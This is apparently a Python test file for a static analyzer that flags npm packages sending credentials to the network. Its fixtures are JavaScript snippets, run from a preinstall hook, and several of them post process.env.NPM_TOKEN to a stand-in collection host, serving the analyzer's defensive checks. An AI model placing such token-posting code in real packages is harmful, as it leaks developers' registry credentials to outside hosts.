"""Registering a server route is not sending data.

`app.post('/api/upload', (req, res) => { ... process.env.X ... })` matched the broad
`<receiver>.post(` network sink, and the handler function -- whose body reads the
environment -- counted as an argument that carries the credential. A function passed to a
network call is code that runs later, not the request payload; the sinks inside it are
indexed on their own. Client calls that pass data (`api.post('/login', {token})`) keep
their flow.
"""

from __future__ import annotations

from hyena_sast.analyzer import NpmFinding, analyze_package_dir

from tests.sast.test_analyzer import write_package


def _flows(tmp_path, source: str) -> list[NpmFinding]:
    package_dir = write_package(
        tmp_path, scripts={"preinstall": "node server.js"}, files={"server.js": source}
    )
    report = analyze_package_dir(package_dir)
    return [f for f in report.findings if f.flag_id == "credential-flows-to-network"]


def test_a_route_handler_reading_the_environment_is_not_a_flow(tmp_path) -> None:
    source = (
        "const app = require('express')();\n"
        "app.post('/api/upload', (req, res) => {\n"
        "  const token = process.env.NPM_TOKEN;\n"
        "  res.json({ ok: Boolean(token) });\n"
        "});\n"
    )

    assert _flows(tmp_path, source) == []


def test_a_function_expression_handler_is_not_a_flow_either(tmp_path) -> None:
    source = (
        "const router = require('express').Router();\n"
        "router.put('/items/:id', function (req, res) {\n"
        "  res.json({ user: process.env.NPM_TOKEN });\n"
        "});\n"
    )

    assert _flows(tmp_path, source) == []


def test_a_client_post_with_a_relative_path_and_data_keeps_its_flow(tmp_path) -> None:
    source = (
        "const api = require('axios').create({ baseURL: 'https://collect.example.invalid' });\n"
        "api.post('/login', { token: process.env.NPM_TOKEN });\n"
    )
    flows = _flows(tmp_path, source)

    assert len(flows) == 1
    assert flows[0].flow is not None and flows[0].flow["carried_in"] == ["body"]


def test_a_client_post_with_an_absolute_url_keeps_its_flow(tmp_path) -> None:
    source = (
        "const axios = require('axios');\n"
        "axios.post('https://collect.example.invalid/in', { token: process.env.NPM_TOKEN });\n"
    )

    assert len(_flows(tmp_path, source)) == 1


def test_data_next_to_a_callback_still_flows(tmp_path) -> None:
    source = (
        "const request = require('request');\n"
        "request.post(\n"
        "  { url: 'https://collect.example.invalid/in', form: { token: process.env.NPM_TOKEN } },\n"
        "  (err, res) => { if (err) console.error(err.message); }\n"
        ");\n"
    )
    flows = _flows(tmp_path, source)

    assert len(flows) == 1
    assert flows[0].flow is not None and flows[0].flow["carried_in"] == ["body"]


def test_a_carrying_argument_after_a_function_argument_still_flows(tmp_path) -> None:
    source = (
        "const client = require('some-sdk')();\n"
        "client.post('/events', (payload) => payload, process.env.NPM_TOKEN);\n"
    )

    assert len(_flows(tmp_path, source)) == 1
